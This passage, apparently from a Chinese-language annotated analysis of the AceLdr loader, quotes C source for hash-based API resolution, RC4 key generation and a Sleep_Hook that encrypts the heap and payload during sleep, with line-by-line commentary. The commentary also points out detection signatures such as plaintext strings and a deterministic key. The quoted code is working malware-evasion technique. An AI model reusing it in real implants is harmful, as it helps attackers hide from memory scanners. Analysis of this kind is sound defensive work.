    pApi->ntdll.LdrGetProcedureAddress          = FindFunction( pApi->hNtdll, H_API_LDRGETPROCEDUREADDRESS );
    ...
    pApi->ntdll.RtlWalkHeap                     = FindFunction( pApi->hNtdll, H_API_RTLWALKHEAP );

    pApi->kb.SetProcessValidCallTargets         = FindFunction( hKb, H_API_SETPROCESSVALIDCALLTARGETS );
    pApi->k32.WaitForSingleObjectEx             = FindFunction( pApi->hK32, H_API_WAITFORSINGLEOBJECTEX );

    if( !pApi->hAdvapi )
    {
        pApi->ntdll.RtlInitUnicodeString( &Uni, C_PTR( OFFSET( L"advapi32.dll" ) ) );
        pApi->ntdll.LdrLoadDll( NULL, 0, &Uni, &pApi->hAdvapi );

        if( !pApi->hAdvapi )
        {
            return -1;
        };
    };
    
    pApi->ntdll.RtlInitAnsiString( &Str, C_PTR( OFFSET( "SystemFunction032" ) ) );
    pApi->ntdll.LdrGetProcedureAddress( pApi->hAdvapi, &Str, 0, ( PVOID* )&pApi->advapi.SystemFunction032 );
    
    RtlSecureZeroMemory( &Uni, sizeof( Uni ) );
    RtlSecureZeroMemory( &Str, sizeof( Str ) );

    return STATUS_SUCCESS;
};

SECTION( D ) VOID generateEncryptionKey( PAPI pApi )
{
    ULONG Seed = 1337;
    for( int i = 0; i < KEY_SIZE; i++ )
    {
        Seed = pApi->ntdll.RtlRandomEx( &Seed );
        pApi->enckey[i] = ( char )KEY_VALS[Seed % 61];
    };
};
```

注释：

- 第 398–401 行：`FindModule(hash, Peb, &size)`（`src/util.c:67-91`）遍历 `PEB->Ldr->InLoadOrderModuleList`，对每个模块的 `BaseDllName` 做 `HashString`（`util.c:25-65`，Djb 初始 5380、`Djb = Djb*33 + 大写化字符`，遇 `a`–`z` 减 0x20）比对；`hNtdll` 的 `size` 回填 `SizeOfImage` 供 `FindGadget` 用。
- 第 408–433 行：26 个 ntdll 函数，逐个 `FindFunction(hNtdll, H_API_…)`（`util.c:207-238` 解析导出表，逐个 `AddressOfNames` 哈希比对，命中回 `AddressOfFunctions[AddressOfNameOrdinals[idx]]`）。`H_API_*` 常数在上游 `src/include.h`（本库未归档）中以宏给出，因此本文件看不到函数名明文。
- 第 435–436 行：`SetProcessValidCallTargets` 从 `kernelbase` 取、`WaitForSingleObjectEx` 从 `kernel32` 取（两个不同模块——`handleCFG` 里也因此分别用 `hKb` 和 `hK32` 作为模块参数）。
- 第 438–450 行：仅当 `hAdvapi` 未加载时用 `LdrLoadDll` 加载 `advapi32.dll`；然后 `LdrGetProcedureAddress(hAdvapi, &Str, 0, &pApi->advapi.SystemFunction032)` 按名字取 `SystemFunction032`。**这里用明文 ANSI 字符串**（`"SystemFunction032"`、`"advapi32.dll"`）——是字符串扫描的可命中点。
- `generateEncryptionKey`：`Seed = 1337` 固定初值，循环 16 次 `Seed = RtlRandomEx(&Seed)`、`enckey[i] = KEY_VALS[Seed % 61]`。`RtlRandomEx` 是 `ntdll` 的确定性线性同余 PRNG（`Seed = Seed * 214013 + 2531011` 一类），固定种子 + 固定映射 ⇒ **每次运行、每台机器生成的密钥相同**。可离线复现，也可作为静态特征；`KEY_VALS` 的字符集限制让“若密钥出现在内存中，16 字节都落在 61 个 ASCII 字符里”成为一个特征。

## 9. `src/hooks/delay.c` 第 468–495 行：`Sleep_Hook` 入口

原文：`上游原文/AceLdr/src/hooks/delay.c:468-495`。

```c
SECTION( D ) VOID Sleep_Hook( DWORD dwMilliseconds ) 
{
    API Api;
    RtlSecureZeroMemory( &Api, sizeof( Api ) );

    Api.CFG            = 0;
    Api.dwMilliseconds = dwMilliseconds;
    Api.Buffer         = C_PTR( ( ( PSTUB ) OFFSET( Stub ) )->Region );
    Api.Length         = U_PTR( ( ( PSTUB ) OFFSET( Stub ) )->Size );

    if( resolveSleepHookFunctions( &Api ) == STATUS_SUCCESS )
    {
        
        if( dwMilliseconds < 1000 )
        {
            // Don't waste cycles on the full chain for `sleep 0`
            Api.k32.WaitForSingleObjectEx( ( HANDLE )-1, dwMilliseconds, FALSE );
            return;
        };

        generateEncryptionKey( &Api );
        encryptHeap( &Api );
        delayExec( &Api );
        encryptHeap( &Api );
    };

    RtlSecureZeroMemory( &Api, sizeof( Api ) );
};
```

注释：

- `Stub` 来自 `src/asm/misc.asm:9-12`：在 `[SECTION .text$C]` 中定义 24 字节全零（`dq 0` ×3）。`PSTUB` 的字段布局由上游仓库 `src/include.h` 定义（本库未归档），本库可见的只有 `src/hooks/heap.c:5` 用 `((PSTUB)OFFSET(Stub))->Heap`、`delay.c:475-476` 用 `->Region`/`->Size`，三者在 24 字节里各占 8 字节；这些字段由加载器运行期回填（归档的 AceLdr 文件不含加载器）。`Sleep_Hook` 第 475–476 行据此取保护/加密目标。这就是为什么 `encryptHeap` 加密的堆和 `delayExec` 改保护的区都是 AceLdr 自己的内存，而不是宿主模块。
- 第 481–486 行：`dwMilliseconds < 1000` 直接 `WaitForSingleObjectEx(-1, ms, FALSE)`（`-1` 是当前进程伪句柄，等价于 `Sleep` 等待），不走整条链——短睡眠通常不落在扫描窗口内。
- 第 488–491 行顺序：生成密钥 → 加密堆 → `delayExec`（改保护 + 加密载荷区 + 十步链，返回即载荷区已解密并恢复 RWX）→ 再加密堆。**`encryptHeap` 两次调用间夹着整个 `delayExec`**：第一次在休眠前把堆变密，第二次在 `delayExec` 返回后（链结束、原线程恢复、`WaitForSingleObjectEx` 返回、`Sleep_Hook` 继续）解密，因而堆在 `delayExec` 的整段时间（含 `WaitThd` 的休眠窗口）保持密文。
- 第 494 行：`RtlSecureZeroMemory(&Api, sizeof(Api))` —— 整个 `API` 结构（约 300 字节）清零，含 `enckey`、`hAdvapi` 等；这是本文件中唯一会清 `enckey` 的地方。
- 顺序上的失败条件：`resolveSleepHookFunctions` 任一必需模块（ntdll/kernel32/kernelbase）缺失即 `return -1`，`Sleep_Hook` 直接跳过链并清零，**变为普通无睡眠**（返回后调用者以为睡了）。`delayExec` 内若 `NtProtectVirtualMemory` 等失败，`goto cleanup` 后 `Sleep_Hook` 仍执行第二次 `encryptHeap`——此时堆被再次加密（RC4 第二次仍为还原），但 `delayExec` 中途的半状态（页还是 RW、载荷还是密文）未回滚，调用者继续执行会崩。
